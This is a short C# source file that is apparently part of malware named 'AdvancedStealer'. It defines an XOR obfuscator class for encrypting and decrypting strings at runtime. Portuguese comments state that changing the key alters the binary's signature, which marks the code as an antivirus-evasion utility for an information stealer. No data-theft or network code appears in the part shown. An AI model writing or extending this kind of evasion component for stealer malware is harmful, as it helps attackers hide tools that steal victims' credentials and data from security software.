using System;
using System.Text;

namespace AdvancedStealer.Utils
{
    public static class Obfuscator
    {
        // Chave XOR. Altere este valor para mudar a assinatura do binário
        private static readonly byte Key = 0x7A; 

        /// <summary>
        /// Descriptografa um array de bytes XOR para string em tempo de execução.
        /// </summary>
        public static string Decrypt(byte[] data)
        {
            if (data == null) return string.Empty;
            byte[] result = new byte[data.Length];
            for (int i = 0; i < data.Length; i++)
            {
                result[i] = (byte)(data[i] ^ Key);
            }
            return Encoding.UTF8.GetString(result);
        }

        /// <summary>
        /// Método auxiliar para você gerar os bytes criptografados durante o desenvolvimento.
        /// </summary>
        public static byte[] Encrypt(string text)
        {
            byte[] data = Encoding.UTF8.GetBytes(text);
            byte[] result = new byte[data.Length];
            for (int i = 0; i < data.Length; i++)
            {
                result[i] = (byte)(data[i] ^ Key);
            }
            return result;
        }
    }
}
